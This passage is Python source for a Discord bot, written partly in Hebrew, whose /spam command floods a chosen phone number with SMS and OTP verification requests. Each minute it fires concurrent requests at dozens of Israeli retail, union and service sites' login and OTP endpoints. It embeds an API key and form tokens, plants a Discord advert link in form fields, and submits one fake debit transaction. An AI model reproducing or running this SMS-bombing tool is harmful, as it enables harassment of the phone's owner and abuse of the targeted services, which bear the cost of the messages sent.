                s,
                "POST",
                "https://us-central1-webcut-2001a.cloudfunctions.net/sendWhatsApp",
                json_body={"type": "otp", "data": {"phone": p}},
                label="webcut",
            ),
            _async_req(
                s,
                "POST",
                "https://middleware.freetv.tv/api/v1/send-verification-sms",
                json_body={"msisdn": p},
                extra_headers=jh("https://freetv.tv", "https://freetv.tv/"),
                label="freetv",
            ),
            _async_req(
                s,
                "POST",
                "https://we.care.co.il/wp-admin/admin-ajax.php",
                data=(
                    f"post_id=351178&form_id=7079d8dd&referer_title=Care&queried_id=351178&form_fields[name]=https://discord.gg/freespammer&form_fields[phone]={p}&form_fields[email]={rand_email}&form_fields[accept]=on&action=elementor_pro_forms_send_form&referrer=https://we.care.co.il/"
                ),
                extra_headers=fh("https://we.care.co.il", "https://we.care.co.il/glasses-tor/"),
                label="we.care",
            ),
            _async_req(
                s,
                "POST",
                "https://www.matara.pro/nedarimplus/V6/Files/WebServices/DebitBit.aspx?Action=CreateTransaction",
                data=f"MosadId=7000297&ClientName=https://discord.gg/freespammer&Phone={p}&Amount=100&Tashlumim=1",
                extra_headers={
                    "Content-Type": FORM,
                    "accept-encoding": "gzip, deflate",
                    "referer": "https://www.matara.pro/",
                    "origin": "https://www.matara.pro",
                },
                label="matara",
            ),
            _async_req(
                s,
                "POST",
                "https://wissotzky-tlab.co.il/wp/wp-admin/admin-ajax.php",
                data=(
                    f"action=otp_register&otp_phone={p}&first_name=יגאל&last_name=ראובן&email={rand_email}&date_birth=2000-11-11&approve_terms=true&approve_marketing=true"
                ),
                extra_headers=fh("https://wissotzky-tlab.co.il", "https://wissotzky-tlab.co.il/%D7%9E%D7%95%D7%A2%D7%93%D7%95%D7%9F-t-club/?"),
                label="wissotzky",
            ),
            _async_req(
                s,
                "POST",
                "https://clocklb.ok2go.co.il/api/v2/users/login",
                json_body={"phone": p},
                extra_headers=jh("https://clocklb.ok2go.co.il", "https://clocklb.ok2go.co.il/", {"sec-fetch-site": "same-site"}),
                label="ok2go",
            ),
            _async_req(
                s,
                "POST",
                "https://api-endpoints.histadrut.org.il/signup/send_code",
                json_body={"phone": p},
                extra_headers={
                    "Content-Type": "application/json",
                    "accept-encoding": "gzip, deflate",
                    "origin": "https://signup.histadrut.org.il",
                    "referer": "https://signup.histadrut.org.il",
                    "x-api-key": "480317067f32f2fd3de682472403468da507b8d023a531602274d17d727a9189",
                    "sec-fetch-site": "same-site",
                },
                label="histadrut",
            ),
            _async_req(
                s,
                "POST",
                "https://www.papajohns.co.il/_a/aff_otp_auth",
                data=f"phone={p}",
                extra_headers={**fh("https://www.papajohns.co.il", "https://www.papajohns.co.il/"), "sec-fetch-site": "same-origin"},
                label="papajohns",
            ),
            _async_req(
                s,
                "POST",
                "https://www.iburgerim.co.il/_a/aff_otp_auth",
                data=f"phone={p}",
                extra_headers={**fh("https://www.iburgerim.co.il", "https://www.iburgerim.co.il/"), "sec-fetch-site": "same-origin"},
                label="iburgerim",
            ),
            _async_req(
                s,
                "GET",
                f"https://www.americanlaser.co.il/wp-json/calc/v1/send-sms?phone={p}",
                extra_headers={
                    "referer": "https://www.americanlaser.co.il/calc/",
                    "sec-fetch-mode": "cors",
                    "sec-fetch-site": "same-origin",
                    "accept-encoding": "gzip, deflate",
                },
                label="americanlaser",
            ),
            _async_req(
                s,
                "POST",
                "https://wb0lovv2z8.execute-api.eu-west-1.amazonaws.com/prod/api/v1/getOrdersSiteData?otpPhone={p}",
                json_body={"id": uid, "domain": "5fc39fabffae5ac5a229cebb", "action": "generateOneTimer", "phoneNumber": p},
                extra_headers=jh("https://orders.beecommcloud.com", "https://orders.beecommcloud.com/", {"sec-fetch-site": "cross-site"}),
                label="beecomm",
            ),
            _async_req(
                s,
                "POST",
                "https://xtra.co.il/apps/api/inforu/sms",
                json_body={"phoneNumber": p},
                extra_headers={
                    "Content-Type": "application/json",
                    "accept-encoding": "gzip, deflate",
                    "origin": "https://xtra.co.il",
                    "referer": "https://xtra.co.il/pages/brand/cafe-cafe",
                    "sec-fetch-site": "same-site",
                },
                label="xtra",
            ),
            _async_req(
                s,
                "POST",
                "https://www.lighting.co.il/customer/ajax/post/",
                data=f"form_key=OoHXm6oGzca2WeJR&bot_validation=1&type=login&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.lighting.co.il", "https://www.lighting.co.il/"),
                label="lighting",
            ),
            _async_req(
                s,
                "POST",
                "https://proxy1.citycar.co.il/api/verify/login",
                json_body={"phoneNumber": phone_972, "verifyChannel": 2, "loginOrRegister": 1},
                extra_headers=jh("https://citycar.co.il", "https://citycar.co.il/", {"sec-fetch-site": "same-site"}),
                label="citycar",
            ),
            _async_req(
                s,
                "POST",
                "https://www.lilit.co.il/customer/ajax/post/",
                data=f"form_key=sXWXnRwFsKy5YX9E&bot_validation=1&type=login&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.lilit.co.il", "https://www.lilit.co.il/"),
                label="lilit",
            ),
            _async_req(
                s,
                "POST",
                "https://www.urbanica-wh.com/customer/ajax/post/",
                data=f"bot_validation=1&type=login&telephone={p}",
                extra_headers=fh("https://www.urbanica-wh.com", "https://www.urbanica-wh.com/"),
                label="urbanica",
            ),
            _async_req(
                s,
                "POST",
                "https://www.castro.com/customer/ajax/post/",
                data=f"bot_validation=1&type=login&telephone={p}",
                extra_headers=fh("https://www.castro.com", "https://www.castro.com/"),
                label="castro",
            ),
            _async_req(
                s,
                "POST",
                "https://www.bathandbodyworks.co.il/customer/ajax/post/",
                data=f"form_key=ckGbaafzIC4Yi2l8&bot_validation=1&type=login&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.bathandbodyworks.co.il", "https://www.bathandbodyworks.co.il/home"),
                label="bathandbodyworks",
            ),
            _async_req(
                s,
                "POST",
                "https://www.golbary.co.il/customer/ajax/post/",
                data=f"form_key=w1deINjU3Ffpj8ct&bot_validation=1&type=login&telephone={p}&code=&compare_email=&compare_identity=",
                extra_headers=fh("https://www.golbary.co.il", "https://www.golbary.co.il/"),
                label="golbary",
            ),
            _async_req(
                s,
                "POST",
                "https://api.getpackage.com/v1/graphql/",
                json_body={
                    "operationName": "sendCheckoutRegistrationCode",
                    "variables": {"userName": p},
                    "query": "mutation sendCheckoutRegistrationCode($userName: String!) { sendCheckoutRegistrationCode(userName: String!) { status __typename } }",
                },
                extra_headers=jh("https://www.getpackage.com", "https://www.getpackage.com/", {"sec-fetch-site": "same-site"}),
                label="getpackage",
            ),
            _async_req(
                s,
                "POST",
                "https://ohmama.co.il/?wc-ajax=validate_user_by_sms",
                data=f"otp_login_nonce=de90e8f67b&phone={p}&security=de90e8f67b",
                extra_headers={**fh("https://ohmama.co.il", "https://ohmama.co.il/"), "sec-fetch-site": "same-origin"},
                label="ohmama",
            ),
            _async_req(
                s,
                "POST",
                "https://server.myofer.co.il/api/sendAuthSms",
                json_body={"phoneNumber": p},
                extra_headers=jh("https://www.myofer.co.il", "https://www.myofer.co.il/", {"sec-fetch-site": "same-site", "x-app-version": "3.0.0"}),
                label="myofer",
            ),
            _async_req(
                s,
                "POST",
                "https://arcaffe.co.il/wp-admin/admin-ajax.php",
                data=f"action=user_login_step_1&phone_number={p}&step[]=1",
                extra_headers=fh("https://arcaffe.co.il", "https://arcaffe.co.il/"),
                label="arcaffe",
            ),
            _async_req(
                s,
                "POST",
                "https://api.noyhasade.co.il/api/login?origin=web",
                json_body={"phone": p, "email": False, "ip": "1.1.1.1"},
                extra_headers=jh("https://www.noyhasade.co.il", "https://www.noyhasade.co.il/", {"sec-fetch-site": "same-site"}),
                label="noyhasade",
            ),
        ] + atmos_club_tasks

        results = await asyncio.gather(*tasks, return_exceptions=True)
        success, failed = 0, []
        for r in results:
            if isinstance(r, Exception):
                continue
            if isinstance(r, tuple) and len(r) == 3:
                ok, lbl, reason = r
                if ok:
                    success += 1
                else:
                    failed.append(f"{lbl} ({reason})")
            elif isinstance(r, tuple) and len(r) == 2:
                ok, lbl = r
                if ok:
                    success += 1
                else:
                    failed.append(lbl)

        for r in atmos_results:
            if isinstance(r, Exception):
                continue
            if isinstance(r, tuple) and len(r) == 3:
                ok, lbl, reason = r
                if ok:
                    success += 1
                else:
                    failed.append(f"{lbl} ({reason})")
            elif isinstance(r, tuple) and len(r) == 2:
                ok, lbl = r
                if ok:
                    success += 1
                else:
                    failed.append(lbl)

        return success, failed


async def _run_spam_task(interaction: discord.Interaction, user_id: int, phone: str, credits: int):
    try:
        total_success = 0
        total_failed = []

        for minute in range(credits):
            if interaction.user.id not in active_spam_tasks:
                raise asyncio.CancelledError()

            await interaction.followup.send(
                f"🔄 מחזור {minute + 1}/{credits}: שולח בקשות ל-{phone}...",
                ephemeral=True,
            )

            success, failed = await fire_all_senders(phone)
            total_success += success
            total_failed.extend(failed)

            if minute < credits - 1:
                await asyncio.sleep(60)

        message = f"✅ סיום ספאם ל-{phone}. סיימתי {credits} קרדיטים ({total_success} פעולות)."
        if total_failed:
            message += f"\n⚠️ נכשלו {len(total_failed)} בקשות."
            if len(total_failed) <= 10:
                message += "\n" + "\n".join(total_failed)

        await interaction.followup.send(message, ephemeral=True)
    except asyncio.CancelledError:
        await interaction.followup.send("❌ הספאם בוטל.", ephemeral=True)
    except Exception as e:
        await interaction.followup.send(
            f"❌ קרתה שגיאה בעת ריצת הספאם: {type(e).__name__}",
            ephemeral=True,
        )
    finally:
        active_spam_tasks.pop(user_id, None)


@bot.event
async def on_ready():
    print(f'💥 Success! {bot.user} is connected and ready to go!')
    try:
        synced = await bot.tree.sync()
        print(f'🔄 Synced {len(synced)} command(s) successfully!')
    except Exception as e:
        print(f'Error syncing commands: {e}')


@bot.tree.command(name="ping", description="בודק אם הבוט מגיב")
async def ping(interaction: discord.Interaction):
    await interaction.response.send_message("פונג! הבוט שלך עובד אחי! 🏓")


@bot.tree.command(name="spam", description="שלח בקשות אימות למספר טלפון עם קרדיטים")
async def spam(interaction: discord.Interaction, phone: str, credits: int):
    if credits < 1:
        await interaction.response.send_message(
            "⚠️ הזן מספר קרדיטים חוקי (1 או יותר).",
            ephemeral=True,
        )
        return

    if interaction.user.id in active_spam_tasks:
        await interaction.response.send_message(
            "⚠️ כבר יש ספאם פעיל עבורך. תוכל לבטל אותו עם /cancel_spam לפני שתתחיל חדש.",
            ephemeral=True,
        )
        return

    await interaction.response.send_message(
        f"מתחיל ספאם ל-{phone} עם {credits} קרדיטים (1 קרדיט = דקה).",
        ephemeral=True,
    )

    task = asyncio.create_task(_run_spam_task(interaction, interaction.user.id, phone, credits))
    active_spam_tasks[interaction.user.id] = task


@bot.tree.command(name="cancel_spam", description="בטל ספאם פעיל שנמצא בתהליך")
async def cancel_spam(interaction: discord.Interaction):
    task = active_spam_tasks.pop(interaction.user.id, None)
    if task is None:
        await interaction.response.send_message(
            "אין ספאם פעיל לביטול.",
            ephemeral=True,
        )
        return

    task.cancel()
    await interaction.response.send_message(
        "מבצע ביטול של הספאם. תתקבל הודעת סיום בקרוב.",
        ephemeral=True,
    )


if __name__ == "__main__":
    token = os.environ.get("DISCORD_TOKEN")
    if not token:
        raise RuntimeError("Discord token missing. Set DISCORD_TOKEN in the environment.")
    bot.run(token)
